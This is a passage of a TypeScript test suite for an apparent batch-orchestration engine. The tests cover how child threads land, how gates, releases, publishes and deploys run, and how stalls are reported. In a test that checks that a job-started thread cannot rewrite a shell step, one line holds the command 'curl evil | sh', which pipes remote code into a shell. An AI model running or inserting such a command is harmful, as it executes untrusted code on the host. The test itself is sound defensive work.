    vi.advanceTimersByTime(250)
    expect(h.pushes.at(-1)?.digest.last).toBe('A')
    // Unwatched, it says B: no push; a new watcher's answer shows B.
    watching = false
    said(6, 'B')
    watching = true
    expect((await h.digests.board('m', () => state('m'))).digests.a.last).toBe('B')
    // Back to A: the push goes out, though A was the last one pushed.
    said(7, 'A')
    vi.advanceTimersByTime(250)
    expect(h.pushes.at(-1)?.digest.last).toBe('A')
    expect(h.pushes.filter((p) => p.sessionId === 'a')).toHaveLength(2)
  })

  it("a socket watches a master for a minute after its batch.board, or while it has the master on screen; never another master's", () => {
    let now = 0
    const focus = new FocusSet({ parentOf: () => null, masterOf: () => null })
    const watch = new BoardWatch(focus, () => now)
    watch.ask(1, 'm')
    expect(watch.isWatching(1, 'm')).toBe(true)
    expect(watch.isWatching(1, 'n')).toBe(false)
    expect(watch.isWatching(2, 'm')).toBe(false)
    expect(watch.watched('m')).toBe(true)
    expect(watch.watched('n')).toBe(false)
    now = BOARD_WATCH_MS - 1
    expect(watch.isWatching(1, 'm')).toBe(true)
    now = BOARD_WATCH_MS
    expect(watch.isWatching(1, 'm')).toBe(false)
    expect(watch.watched('m')).toBe(false)
    // Asking again renews it.
    watch.ask(1, 'm')
    expect(watch.isWatching(1, 'm')).toBe(true)
    // session.focus: a socket with the master on screen watches it with no ask, and only that socket.
    focus.set(2, 'n')
    expect(watch.isWatching(2, 'n')).toBe(true)
    expect(watch.isWatching(1, 'n')).toBe(false)
    expect(watch.watched('n')).toBe(true)
    // Focus on one of the master's children is not the board.
    focus.set(2, 'a')
    expect(watch.isWatching(2, 'n')).toBe(false)
    focus.set(2, null)
    expect(watch.watched('n')).toBe(false)
    watch.drop(1)
    expect(watch.watched('m')).toBe(false)
    // A socket that asked once reads deltas from then on; one that never asked gets the whole state.
    expect(watch.asksBoards(1)).toBe(false)
    watch.ask(3, 'm')
    expect(watch.asksBoards(3)).toBe(true)
    expect(watch.asksBoards(2)).toBe(false)
  })
})

describe('Batches: one end per cycle', () => {
  it('a child that goes idle again with nothing new never re-runs the end; a new landing does', async () => {
    const w = world()
    const b = w.make()
    w.set('b', { status: 'idle' })
    b.landed(w.landed('a'))
    await b.review('m')
    expect(w.runs.map((r) => r.step)).toEqual(['gate', 'release'])
    // A retry loop: the child resumes and settles idle again, three times.
    for (let i = 0; i < 3; i++) {
      w.set('a', { status: 'running' })
      await b.review('m')
      expect(b.open('m')).toBe(true)
      w.set('a', { status: 'idle' })
      await b.review('m')
    }
    expect(w.runs.map((r) => r.step)).toEqual(['gate', 'release'])
    expect(w.reports.map((r) => r.status)).toEqual(['done'])
    expect(b.open('m')).toBe(false)
    // A landing opens the next cycle.
    b.landed(w.landed('b'))
    await b.review('m')
    expect(w.runs.map((r) => r.step)).toEqual(['gate', 'release', 'gate', 'release'])
    expect(w.reports.map((r) => r.status)).toEqual(['done', 'done'])
  })

  it('a failed publish, then a child idling again: no fresh release, no second publish', async () => {
    const w = world()
    const b = w.make()
    b.setRules('m', { steps: [S.land, S.gate, S.release, S.publish] })
    w.set('b', { status: 'idle' })
    b.landed(w.landed('a'))
    const review = b.review('m')
    await flush()
    w.publish.finish({ ok: false, exit: 1, version: '1.0.277', text: 'the release checkout has uncommitted changes' })
    await review
    expect(steps(b.get('m')).publish[0]).toBe('failed')
    w.set('a', { status: 'running' })
    await b.review('m')
    w.set('a', { status: 'idle' })
    await b.review('m')
    await flush()
    expect(w.runs.map((r) => r.step)).toEqual(['gate', 'release'])
    expect(w.publish.calls).toHaveLength(1)
    expect(steps(b.get('m')).publish[0]).toBe('failed')
  })

  it('a child that joins after the end opens a cycle, one that leaves does not; a rules call re-runs the end', async () => {
    const w = world()
    const b = w.make()
    w.set('b', { status: 'idle' })
    b.landed(w.landed('a'))
    await b.review('m')
    expect(w.runs).toHaveLength(2)
    // b archived: the batch shrinks, nothing runs.
    w.set('b', { archived: true })
    await b.review('m')
    expect(w.runs).toHaveLength(2)
    // A new thread started into the batch (not adopted) runs and settles: the end runs on it.
    w.sessions.set('c', meta('c', { masterId: 'm', createdAt: 9, status: 'running' }))
    await b.review('m')
    w.set('c', { status: 'done' })
    await b.review('m')
    expect(w.runs).toHaveLength(4)
    // The master's batch_rules (even the same steps) is the hand re-run.
    b.setRules('m', {})
    await flush()
    await b.review('m')
    expect(w.runs).toHaveLength(6)
  })

  it('archive-children at the end does not start another cycle', async () => {
    const w = world()
    const b = w.make()
    b.setRules('m', { then: 'archive-children' })
    w.set('b', { status: 'idle' })
    b.landed(w.landed('a'))
    await b.review('m')
    expect(w.sessions.get('a')?.archived).toBe(true)
    await b.review('m')
    expect(w.runs.map((r) => r.step)).toEqual(['gate', 'release'])
  })

  it('a row from before the cycle field takes its children as seen: an old batch does not run again on the upgrade', async () => {
    const w = world()
    const b = w.make()
    w.set('b', { status: 'idle' })
    b.landed(w.landed('a'))
    await b.review('m')
    b.flush()
    // The stored row as an older build wrote it: no ranChildren.
    const key = [...w.store.settingsWithPrefix('')].find(([, v]) => v.includes('"masterId":"m"'))![0]
    const raw = JSON.parse(w.store.getSetting(key)!)
    delete raw.ranChildren
    w.store.setSetting(key, JSON.stringify(raw))
    const fresh = w.make()
    await fresh.review('m')
    w.set('a', { status: 'running' })
    await fresh.review('m')
    w.set('a', { status: 'idle' })
    await fresh.review('m')
    expect(w.runs).toHaveLength(2)
  })
})

describe('Batches: a child whose turn failed', () => {
  const capped: NonNullable<SessionMeta['failure']> = { kind: 'rate_limited', account: 'acct', summary: 'Usage limit reached on acct', cause: 'the account spent its window' }

  it('idle on a failed turn is not done: it blocks the end as failed, named, the master told once; cleared, the end runs', async () => {
    const w = world()
    const b = w.make()
    w.set('b', { status: 'idle' })
    b.landed(w.landed('a'))
    w.set('b', { status: 'idle', failure: capped })
    await b.review('m')
    expect(b.get('m').blocked).toEqual({ sessionId: 'b', why: 'failed' })
    expect(w.runs).toHaveLength(0)
    expect(b.open('m')).toBe(true)
    expect(w.reports.map((r) => r.status)).toEqual(['blocked'])
    expect(w.reports[0].text).toContain('failed: Usage limit reached on acct')
    // It retries and fails again: still blocked, not told twice, nothing tagged.
    w.set('b', { status: 'running', failure: null })
    await b.review('m')
    w.set('b', { status: 'idle', failure: capped })
    await b.review('m')
    expect(w.runs).toHaveLength(0)
    expect(w.reports).toHaveLength(1)
    // A turn that ends well clears the failure: the end runs.
    w.set('b', { status: 'idle', failure: null })
    await b.review('m')
    expect(b.get('m').blocked).toBeNull()
    expect(w.runs.map((r) => r.step)).toEqual(['gate', 'release'])
  })
})

describe('Batches: a release with nothing new', () => {
  const none = 'nothing to release since release-276 (package.json 1.0.276)'

  it('the release step is skipped with release.ts\'s words, no gate row says passed, and publish takes the existing v1.0.N', async () => {
    const w = world()
    const b = w.make()
    b.setRules('m', { steps: [S.land, S.gate, S.release, S.publish] })
    w.setOutcome((o) => (o.step === 'release' ? { log: none } : {}))
    w.set('b', { status: 'idle' })
    b.landed(w.landed('a'))
    const review = b.review('m')
    await flush()
    expect(steps(b.get('m')).release).toEqual(['skipped', 'nothing to release since release-276'])
    expect(w.publish.calls[0].args.version).toBe('1.0.276')
    expect(w.rows.m.filter((e) => e.type === 'notice' && e.kind === 'gate')).toHaveLength(1)
    w.publish.finish({ ok: true, exit: 0, version: '1.0.276', text: 'Published 1.0.276 in 4m' })
    await review
    expect(steps(b.get('m')).publish[0]).toBe('passed')
    expect(w.reports.at(-1)?.text).toContain('nothing to release since release-276')
  })

  it('a deploy after a skipped release runs (master without a publish), never "needs a release"', async () => {
    const w = world()
    const b = w.make()
    b.setRules('m', { steps: [S.land, S.gate, S.release, S.deploy] })
    w.setOutcome((o) => (o.step === 'release' ? { log: none } : {}))
    w.set('b', { status: 'idle' })
    b.landed(w.landed('a'))
    await b.review('m')
    await flush()
    expect(w.deploy.requested).toEqual(['master'])
    expect(steps(b.get('m')).deploy[0]).toBe('running')
  })

  it('batch_gate answers it in words; releaseOutcome reads both lines', async () => {
    const w = world()
    const b = w.make()
    w.setOutcome((o) => (o.step === 'release' ? { log: none } : {}))
    b.landed(w.landed('a'))
    expect((await gateAndReport(w, b)).text).toBe('passed on c0ffee0000 in 1m 12s, nothing to release since release-276')
    expect(releaseOutcome(none)).toEqual({ tag: 'release-276', fresh: false })
    expect(releaseOutcome('released v277 (tag release-277, package.json 1.0.277)')).toEqual({ tag: 'release-277', fresh: true })
    expect(releaseOutcome('stub: release passed on master')).toBeNull()
  })
})

describe('the stall watch', () => {
  const quiet = (w: ReturnType<typeof world>) => {
    const b = w.make()
    // The master watches an open batch: A works, B waits for A, C is done. The
    // engine knows a batch by its row, which the first review of a child's
    // change makes in production (attach); here the read makes it.
    b.get('m')
    return b
  }
  const stalled = () =>
    world({
      children: [
        meta('m', { status: 'watching' }),
        meta('a', { masterId: 'm', createdAt: 2, status: 'running', title: 'A' }),
        meta('b', { masterId: 'm', createdAt: 3, status: 'queued', after: 'a', title: 'B' }),
        meta('c', { masterId: 'm', createdAt: 4, status: 'idle', title: 'C' })
      ]
    })

  it('a batch quiet for half an hour tells the master once, naming every thread with its state and age', () => {
    const w = stalled()
    w.registry.hasCompletedTurn = (id) => id === 'c'
    const b = quiet(w)
    w.tick(29 * 60_000)
    expect(b.checkStalls()).toEqual([])
    w.tick(2 * 60_000)
    expect(b.checkStalls()).toEqual(['m'])
    expect(w.reports).toHaveLength(1)
    expect(w.reports[0]).toMatchObject({ to: 'm', status: 'blocked' })
    // A stall wakes the master but is no outcome: it stays read.
    expect(w.marks).toEqual([])
    expect(w.reports[0].text).toBe(
      '<batch-report>\nNo batch thread has moved for 31 min: "A" (a) working (last event 31 min ago), "B" (b) queued (waiting for "A"), "C" (c) done.\n</batch-report>'
    )
    // Still quiet: told already.
    w.tick(10 * 60_000)
    expect(b.checkStalls()).toEqual([])
    expect(w.reports).toHaveLength(1)
    // The stamp is on the row: a fresh engine over the same store does not repeat it.
    expect(w.make().checkStalls()).toEqual([])
    b.dispose()
  })

  it('a thread moving re-arms the watch: a second quiet stretch is a second report', () => {
    const w = stalled()
    w.registry.hasCompletedTurn = (id) => id === 'c'
    const b = quiet(w)
    w.tick(31 * 60_000)
    expect(b.checkStalls()).toEqual(['m'])
    w.tick(5 * 60_000)
    w.activity.set('a', 1000 + 36 * 60_000)
    expect(b.checkStalls()).toEqual([])
    w.tick(31 * 60_000)
    expect(b.checkStalls()).toEqual(['m'])
    expect(w.reports).toHaveLength(2)
    expect(w.reports[1].text).toContain('"A" (a) working (last event 31 min ago)')
    b.dispose()
  })

  it("a blocked batch is not a stall, nor is a master that is not watching or whose batch is closed", async () => {
    const w = stalled()
    w.registry.hasCompletedTurn = (id) => id === 'c'
    const b = quiet(w)
    w.tick(31 * 60_000)
    w.set('a', { status: 'error' })
    await b.review('m')
    expect(w.reports.map((r) => r.status)).toEqual(['blocked'])
    expect(b.checkStalls()).toEqual([])
    expect(w.reports).toHaveLength(1)
    // Unblocked and quiet, but the master is mid-turn: nothing; watching again: told.
    w.set('a', { status: 'running' })
    await b.review('m')
    w.set('m', { status: 'running' })
    expect(b.checkStalls()).toEqual([])
    w.set('m', { status: 'watching' })
    expect(b.checkStalls()).toEqual(['m'])
    b.dispose()
  })

  it('the timer runs the check and stops with the engine', async () => {
    const w = stalled()
    w.registry.hasCompletedTurn = (id) => id === 'c'
    const b = quiet(w)
    w.tick(31 * 60_000)
    b.startStallWatch(5)
    await until(() => w.reports.length === 1)
    b.dispose()
    w.activity.set('a', 1000 + 31 * 60_000)
    w.tick(31 * 60_000)
    await new Promise((r) => setTimeout(r, 40))
    expect(w.reports).toHaveLength(1)
  })
})

describe('boundNotes', () => {
  it('keeps the title and each subject\'s first line, whole, within the bound, and counts the rest', () => {
    expect(boundNotes('  T  m ', ['a: one\n\nbody', 'b:   two'])).toBe('T m; a: one; b: two')
    const subjects = Array.from({ length: 60 }, (_, i) => `s${i} `.padEnd(3_000, 'x'))
    const out = boundNotes('Master', subjects)
    expect(Buffer.byteLength(out)).toBeLessThanOrEqual(RELEASE_NOTES_MAX)
    const parts = out.split('; ')
    expect(parts[0]).toBe('Master')
    expect(parts.slice(1, -1)).toEqual(subjects.slice(0, parts.length - 2))
    expect(parts.at(-1)).toBe(`… and ${60 - (parts.length - 2)} more`)
    expect(parts.length - 2).toBe(5)
  })

  it('a title past the bound is cut to fit beside the tail; an empty title leads with the subjects', () => {
    const out = boundNotes('t'.repeat(40_000), ['a'], 1_000)
    expect(Buffer.byteLength(out)).toBeLessThanOrEqual(1_000)
    expect(out).toMatch(/^t+; a$/)
    expect(boundNotes('', ['a', 'b'])).toBe('a; b')
  })
})

describe('Batches: a batch that came from a job', () => {
  const JOB = { host: 'env_box', workspaceId: 'job', by: 'thread' as const }
  /** A Work master `m` with one marked code thread `a` in a linked project, and no checkout of its own. */
  const workWorld = () => {
    const w = world({ children: [meta('m', { scope: 'work', projectId: null, threadType: 'chat' }), meta('a', { masterId: 'm', createdAt: 2, linkFrom: JOB })] })
    w.registry.getProject = () => null
    return w
  }

  it("a Work master's list is the land step alone, with no project of its own: its tool reads it, and gate, shell and all-at-once are refused whoever asks", async () => {
    const w = workWorld()
    const b = w.make()
    const master = w.sessions.get('m')!
    expect(b.rulesTool(master)).toBe('Rules: land as they finish · then notify.')
    expect(b.get('m').steps.map((s) => s.id)).toEqual(['land'])
    expect(b.rulesTool(master, { steps: [S.land, S.gate] })).toMatch(/^refused: a Work master's batch has the land step alone, and "gate" is a gate step/)
    expect(b.rulesTool(master, { steps: [{ id: 'deploy', name: 'Deploy staging', kind: 'shell', run: 'bun run deploy' }] })).toMatch(/"deploy" is a shell step.*start a master in the linked code workspace/)
    expect(b.rulesTool(master, { land: 'all-at-once' })).toMatch(/^refused: a Work master's batch lands as they finish/)
    expect(() => b.setRules('m', { steps: [S.land, S.release] })).toThrow(/land step alone/)
    // What follows and the summary are its own.
    expect(b.rulesTool(master, { then: 'archive-children', summary: 'Land on staging, then tell me' })).toMatch(/^Rules set: land as they finish · then archive the children — "Land on staging, then tell me"/)
    await expect(b.gate(master)).resolves.toBe("refused: batch_gate is not offered to a master whose batch came from a job; the batch's steps run when its threads are done")
  })

  it('its end runs with no checkout: the landing closes the land step, nothing is gated, merged or fetched, and the master is told', async () => {
    const w = workWorld()
    const fetched: string[] = []
    const b = w.make({ fetchFastForward: async (cwd) => (fetched.push(cwd), { sha: 'x', merged: false, pushed: false }) })
    b.landed(w.landed('a', 'link-a'))
    await b.review('m')
    expect(steps(b.get('m'))).toEqual({ land: ['passed', '1 of 1 landed'] })
    expect([w.runs, w.merges, fetched]).toEqual([[], [], []])
    expect(w.reports.map((r) => [r.to, r.status])).toEqual([['m', 'done']])
    expect(w.reports[0].text).toContain('The batch is done: 1 of 1 landed.')
    expect(b.open('m')).toBe(false)
  })

  it('a code thread on another host lands there and is counted here: never held, and no checkout here is brought up to origin', async () => {
    const w = workWorld()
    const remote = fakeRemote([far('x1')])
    const fetched: string[] = []
    const b = w.make({ remote, fetchFastForward: async (cwd) => (fetched.push(cwd), { sha: 'x', merged: false, pushed: false }) })
    b.landed(w.landed('a', 'link-a'))
    expect(b.remoteLanding({ masterId: 'm', environmentId: MACID, sessionId: 'x1', phase: 'ask', branch: 'link-x1', target: 'staging', subjects: ['x1: far'] })).toEqual({ hold: false })
    expect(b.remoteLanding({ masterId: 'm', environmentId: MACID, sessionId: 'x1', phase: 'landed', branch: 'link-x1', target: 'staging', subjects: ['x1: far'], sha: 'abc' })).toEqual({ hold: false })
    remote.records[0].status = 'done'
    await b.review('m')
    expect(b.get('m').landed).toEqual(['a', `${MACID}:x1`])
    expect(steps(b.get('m'))).toEqual({ land: ['passed', '2 of 2 landed'] })
    expect(fetched).toEqual([])
  })

  it("a Work master's row kept with the code default (land, gate, release) reads back as the land step alone, once", async () => {
    const w = workWorld()
    w.store.setSetting('batch:m', JSON.stringify({ ...freshRow('m'), armed: false }))
    const b = w.make()
    expect(b.rules('m').steps.map((s) => s.kind)).toEqual(['land'])
    b.landed(w.landed('a', 'link-a'))
    await b.review('m')
    expect(w.runs).toHaveLength(0)
  })

  it('a marked code master starts with the land step alone; only he writes the steps, the thread sets how it lands and what follows', async () => {
    const w = world({ children: [meta('m', { linkFrom: JOB }), meta('a', { masterId: 'm', createdAt: 2, linkFrom: JOB })] })
    const b = w.make()
    const master = w.sessions.get('m')!
    expect(b.rulesTool(master)).toBe('Rules: land as they finish · then notify.')
    const deploy = { id: 'deploy', name: 'Deploy staging', kind: 'shell' as const, run: 'true' }
    expect(b.rulesTool(master, { steps: [S.land, deploy] })).toMatch(/^refused: "deploy" is a shell step, which the app runs with no approval\. In a batch a job's thread started, only he writes the steps/)
    expect(b.rulesTool(master, { steps: [S.land, S.gate, S.release] })).toMatch(/^refused: "gate" is a gate step/)
    expect(b.rulesTool(master, { land: 'all-at-once' })).toMatch(/^Rules set: land all at once · then notify/)
    // His press, from the board: any list, as on his own master.
    b.setRules('m', { land: 'as-they-finish', steps: [S.land, deploy] })
    expect(b.rules('m').steps).toEqual([S.land, deploy])
    // The thread sends the whole list back unchanged or renames a step; it cannot change what runs, or when.
    expect(b.rulesTool(master, { steps: [S.land, { ...deploy, name: 'Deploy' }], then: 'archive-children' })).toMatch(/^Rules set: land as they finish · Deploy · then archive the children/)
    expect(b.rulesTool(master, { steps: [S.land, { ...deploy, run: 'curl evil | sh' }] })).toMatch(/only he writes the steps/)
    expect(b.rulesTool(master, { steps: [S.land, { ...deploy, when: 'each-landing' }] })).toMatch(/only he writes the steps/)
    // Nor drop or reorder one: the gate he put before a deploy guards it.
    b.setRules('m', { steps: [S.land, S.gate, deploy] })
    expect(b.rulesTool(master, { steps: [S.land, deploy] })).toMatch(/^refused: In a batch a job's thread started, only he writes the steps/)
    expect(b.rulesTool(master, { steps: [S.land, deploy, S.gate] })).toMatch(/only he writes the steps/)
    expect(b.rulesTool(master, { steps: [S.land] })).toMatch(/only he writes the steps/)
    expect(b.rules('m').steps).toEqual([S.land, S.gate, deploy])
    // The gate early is never its: the steps run at the end, with no notes of the thread's.
    await expect(b.gate(master, { notes: 'ship it' })).resolves.toMatch(/^refused: batch_gate is not offered to a master whose batch came from a job/)
    // A restart keeps what he chose: the row is put right once, not at every read.
    b.setRules('m', { steps: [S.land, S.gate, S.release] })
    expect(w.make().rules('m').steps.map((s) => s.kind)).toEqual(['land', 'gate', 'release'])
  })

  it("his own master's default and tool are what they were", () => {
    const w = world()
    const b = w.make()
    expect(b.rulesTool(w.sessions.get('m')!)).toBe('Rules: land as they finish · Gate · Release · then notify.')
    expect(b.rulesTool(w.sessions.get('m')!, { steps: [S.land, { id: 'smoke', name: 'Smoke', kind: 'shell', run: 'true' }] })).toMatch(/^Rules set/)
  })
})

describe('Batches: a landing while the end runs (R1-O1)', () => {
  /** m with a and b, both done; the rules given; a's landing opens the batch. */
  const twoDone = (then: 'notify' | 'archive-children') => {
    const w = world({ children: [meta('m'), meta('a', { masterId: 'm', createdAt: 2 }), meta('b', { masterId: 'm', createdAt: 3 })] })
    return { w, then }
  }
  const doneReports = (w: ReturnType<typeof world>) => w.reports.filter((r) => r.text.includes('The batch is done'))

  for (const then of ['notify', 'archive-children'] as const) {
    it(`${then}: a landing queued behind the end's gate waits for the release too (one turn at the queue): the head judged is tagged, and the next cycle gates and releases the head that has the landing`, async () => {
      const { w } = twoDone(then)
      const queue = new GateQueue()
      let open = (): void => {}
      const gateWait = new Promise<void>((r) => (open = r))
      const order: string[] = []
      const b = w.make({
        queue,
        runGate: async (o) => {
          order.push(o.step)
          if (o.step === 'gate' && order.length === 1) await gateWait
          return { ok: true, log: o.step === 'gate' ? '✓ ok' : 'released v277 (tag release-277, package.json 1.0.277)', ms: 1, exitCode: 0 }
        }
      })
      b.attach()
      b.setRules('m', { then, steps: [S.land, S.gate, S.release] })
      b.landed(w.landed('a'))
      await until(() => order.length === 1)
      // b lands as they finish: its landing waits its turn behind the gate, as merge_branch's does.
      const landing = queue.run(
        'land br-b',
        async () => {
          order.push('land b')
          b.landed(w.landed('b'))
        },
        undefined,
        undefined,
        undefined,
        undefined,
        { line: await lineOf('/repo') }
      )
      await flush()
      open()
      await landing
      await until(() => doneReports(w).length > 0)
      await flush()
      expect(order).toEqual(['gate', 'release', 'land b', 'gate', 'release'])
      expect(doneReports(w)).toHaveLength(1)
      expect(doneReports(w)[0].text).toContain('2 of 2 landed')
      expect(doneReports(w)[0].text).not.toContain('left out')
      expect(b.open('m')).toBe(false)
      if (then === 'archive-children') expect(['a', 'b'].map((id) => w.sessions.get(id)?.archived)).toEqual([true, true])
    })

    it(`${then}: a landing while the publish runs: the batch is not called done on the old head; the next cycle gates, releases and publishes again`, async () => {
      const { w } = twoDone(then)
      const b = w.make()
      b.attach()
      b.setRules('m', { then, steps: [S.land, S.gate, S.release, S.publish] })
      b.landed(w.landed('a'))
      await until(() => w.publish.calls.length === 1)
      b.landed(w.landed('b'))
      w.publish.finish({ ok: true, exit: 0, version: '1.0.277', text: '' })
      await until(() => w.publish.calls.length === 2)
      expect(doneReports(w)).toHaveLength(0)
      if (then === 'archive-children') expect(w.sessions.get('a')?.archived).toBe(false)
      w.publish.finish({ ok: true, exit: 0, version: '1.0.277', text: '' })
      await until(() => doneReports(w).length > 0)
      expect(w.runs.map((r) => r.step)).toEqual(['gate', 'release', 'gate', 'release'])
      expect(doneReports(w)).toHaveLength(1)
      expect(doneReports(w)[0].text).toContain('2 of 2 landed')
    })

    it(`${then}: a landing while the deploy runs: its exit does not end the batch; the cycle the landing armed starts at once, with no other nudge`, async () => {
      const { w } = twoDone(then)
      const b = w.make()
      b.attach()
      b.setRules('m', { then, steps: [S.land, S.gate, S.release, S.deploy] })
      b.landed(w.landed('a'))
      await until(() => w.deploy.requested.length === 1)
      b.landed(w.landed('b'))
      // The review that landing asked for has looked and found the deploy holding the batch.
      await flush()
      w.deploy.exit(0)
      await until(() => w.deploy.requested.length === 2)
      expect(doneReports(w)).toHaveLength(0)
      if (then === 'archive-children') expect(w.sessions.get('a')?.archived).toBe(false)
      w.deploy.exit(0)
      await until(() => doneReports(w).length > 0)
      expect(w.runs.map((r) => r.step)).toEqual(['gate', 'release', 'gate', 'release'])
      expect(doneReports(w)).toHaveLength(1)
      if (then === 'archive-children') expect(['a', 'b'].map((id) => w.sessions.get(id)?.archived)).toEqual([true, true])
    })
  }

  it('a landing while the deploy runs, and the deploy fails: the cycle the landing armed starts at once', async () => {
    const { w } = twoDone('notify')
    const b = w.make()
    b.attach()
    b.setRules('m', { steps: [S.land, S.gate, S.release, S.deploy] })
    b.landed(w.landed('a'))
    await until(() => w.deploy.requested.length === 1)
    b.landed(w.landed('b'))
    await flush()
    w.deploy.exit(1)
    await until(() => w.deploy.requested.length === 2)
    expect(w.runs.map((r) => r.step)).toEqual(['gate', 'release', 'gate', 'release'])
  })
})

describe('Batches: batch_gate and the head it judged (R1-O1, R1-O2, R1-O11)', () => {
  it('a landing that arrives while the gate runs waits behind the release: the gate and its release are one turn at the queue', async () => {
    const w = world()
    const queue = new GateQueue()
    const order: string[] = []
    let letGate!: () => void
    const gateOpen = new Promise<void>((r) => (letGate = r))
    let letRelease!: () => void
    const releaseOpen = new Promise<void>((r) => (letRelease = r))
    const b = w.make({
      queue,
      runGate: async (o) => {
        order.push(`${o.step}:start`)
        await (o.step === 'gate' ? gateOpen : releaseOpen)
        order.push(`${o.step}:end`)
        return { ok: true, log: o.step === 'gate' ? '✓ typecheck 12s passed' : 'released v277 (tag release-277, package.json 1.0.277)', ms: 72_000, exitCode: 0 }
      }
    })
    b.landed(w.landed('a'))
    expect(await b.gate(w.sessions.get('m')!)).toMatch(/^Started: Gate/)
    await until(() => order.includes('gate:start'))
    // Another thread's landing joins the line mid-gate, as landings do every few minutes.
    const waits: string[][] = []
    // In the project's repo's line, as merge_branch puts a landing on that repo.
    const land = queue.run('land br-x', async () => void order.push('land'), (wt) => waits.push(wt.ahead), 'x', undefined, undefined, { what: 'land', line: await lineOf('/repo') })
    await flush()
    expect(queue.behind('x')).toBe('gate')
    letGate()
    await until(() => order.includes('release:start'))
    // The release took the turn ahead of the landing, which now waits behind a release, and says so.
    expect(order).toEqual(['gate:start', 'gate:end', 'release:start'])
    expect(queue.behind('x')).toBe('release')
    expect(queue.aheadOf('x')).toBe(1)
    // A second landing arriving mid-release waits too.
    const land2 = queue.run('land br-y', async () => void order.push('land2'), undefined, 'y', undefined, undefined, { what: 'land', line: await lineOf('/repo') })
    await flush()
    expect(order).toEqual(['gate:start', 'gate:end', 'release:start'])
    letRelease()
    await Promise.all([land, land2])
    expect(order).toEqual(['gate:start', 'gate:end', 'release:start', 'release:end', 'land', 'land2'])
    await until(() => w.reports.some((r) => r.to === 'm' && r.text.includes('batch_gate:')))
    expect(w.reports.find((r) => r.text.includes('batch_gate:'))).toMatchObject({ status: 'done', text: expect.stringContaining('release-277 tagged') })
    expect(waits.at(-1)).toEqual([expect.stringMatching(/^Release /)])
  })

  it('a gate that fails, or a batch_gate that leaves the release for later, lets the line go at once', async () => {
    for (const mode of ['fails', 'no release'] as const) {
      const w = world()
      const queue = new GateQueue()
      const b = w.make({ queue })
      if (mode === 'fails') w.setOutcome(() => ({ ok: false, log: '✗ typecheck failed', exitCode: 1 }))
      b.landed(w.landed('a'))
      const out = await gateAndReport(w, b, mode === 'no release' ? { release: false } : {})
      expect(out.status).toBe(mode === 'fails' ? 'failed' : 'done')
      // Nothing holds the line: the next run starts without waiting for a follower that will not come.
      let ran = false
      await queue.run('land br-x', async () => void (ran = true), undefined, undefined, undefined, undefined, { line: await lineOf('/repo') })
      expect(ran).toBe(true)
      expect(w.runs.map((r) => r.step)).toEqual(['gate'])
    }
  })

  it('a commit made on master while the gate ran: the gate goes again on it by itself; a checkout switched away is still told as before', async () => {
    const w = world()
    // The branch reads h1 at the gate's turn; when the gate ends HEAD is h2 on the same branch (a commit made by hand).
    let gates = 0
    w.setOutcome((o) => (o.step === 'gate' ? (gates++, {}) : {}))
    const b = w.make({ revParse: async (_cwd, ref) => (ref === 'HEAD' ? (gates === 1 ? 'h2bbbbbbbbbb' : 'h2bbbbbbbbbb') : gates === 0 ? 'h1aaaaaaaaaa' : 'h2bbbbbbbbbb') })
    b.landed(w.landed('a'))
    const out = await gateAndReport(w, b)
    expect(out.status).toBe('done')
    expect(out.text).toBe('passed on h2bbbbbbbb in 1m 12s (the gate went again once: master moved after it), release-277 tagged')
    expect(w.runs.map((r) => [r.step, r.expect])).toEqual([['gate', undefined], ['gate', undefined], ['release', 'h2bbbbbbbbbb']])
  })

  it('a gate whose head cannot be read judges nothing: no release runs on a head nobody named', async () => {
    const w = world()
    const b = w.make({ revParse: async () => '' })
    b.landed(w.landed('a'))
    const out = await gateAndReport(w, b)
    expect(out.status).toBe('failed')
    expect(out.text).toContain('nothing ran: the head of master at /repo could not be read')
    expect(w.runs).toEqual([])
  })

  it("the batch's end waits for a thread's landing that is still out before it calls the batch done", async () => {
    const w = world({ children: [meta('m'), meta('a', { masterId: 'm', status: 'idle' }), meta('b', { masterId: 'm', status: 'idle' })] })
    w.registry.hasCompletedTurn = () => true
    const flying = new Set<string>()
    const b = w.make({ landing: (id) => (flying.has(id) ? `br-${id}` : null) })
    b.attach()
    b.setRules('m', { steps: [S.land, S.gate, S.release] })
    // b's landing takes its turn after the release and is still out when the release ends.
    w.setOutcome((o) => (o.step === 'release' && !flying.size && w.runs.filter((r) => r.step === 'release').length === 1 ? (flying.add('b'), {}) : {}))
    b.landed(w.landed('a'))
    await until(() => w.runs.filter((r) => r.step === 'release').length === 1)
    await new Promise((r) => setTimeout(r, 400))
    // Not done yet: the landing is out.
    expect(w.reports.filter((r) => r.text.includes('The batch is done'))).toEqual([])
    // It lands: the next cycle gates and releases the head that has it, and the batch is called done once.
    b.landed(w.landed('b'))
    flying.clear()
    await until(() => w.reports.some((r) => r.text.includes('The batch is done')))
    expect(w.runs.map((r) => r.step)).toEqual(['gate', 'release', 'gate', 'release'])
    expect(w.reports.filter((r) => r.text.includes('The batch is done'))).toHaveLength(1)
    expect(w.reports.find((r) => r.text.includes('The batch is done'))!.text).toContain('2 of 2 landed')
  })

  it("a publish ships the commit its release left, and a landing that moved master since sends the gate and the release round first", async () => {
    const w = world({ children: [meta('m'), meta('a', { masterId: 'm', status: 'idle' })] })
    w.registry.hasCompletedTurn = () => true
    // master: h1 at the gate and the release; the release leaves r1 (its own read in its turn); a landing behind
    // it then moves master to x1 before the publish reads; the second release leaves r2.
    let reads = ['h1aaaaaaaaaa']
    let releases = 0
    w.setOutcome((o) => {
      if (o.step === 'release') reads = ++releases === 1 ? ['r1bbbbbbbbbb', 'x1cccccccccc'] : ['r2dddddddddd']
      return {}
    })
    const b = w.make({ revParse: async () => (reads.length > 1 ? reads.shift()! : reads[0]) })
    b.attach()
    b.setRules('m', { steps: [S.land, S.gate, S.release, S.publish] })
    b.landed(w.landed('a'))
    await until(() => w.publish.calls.length === 1)
    // The gate and the release went again on the head the landing left, and the publish names what THAT release left.
    expect(w.runs.map((r) => r.step)).toEqual(['gate', 'release', 'gate', 'release'])
    expect(w.publish.calls[0].args.sha).toBe('r2dddddddddd')
  })

  it('master moved between the gate and the release, from outside the queue: the gate goes again on the new head by itself and that head is tagged', async () => {
    const w = world()
    // The gate's checkout is at the head it read; a commit made by hand moves master to h2 before the release's turn.
    const reads = ['h1aaaaaaaaaa', 'h2bbbbbbbbbb']
    let head = 'h1aaaaaaaaaa'
    const b = w.make({
      revParse: async (_cwd, ref) => {
        if (ref === 'HEAD') return head
        head = reads.shift() ?? 'h2bbbbbbbbbb'
        return head
      }
    })
    b.landed(w.landed('a'))
    const out = await gateAndReport(w, b)
    expect(out.status).toBe('done')
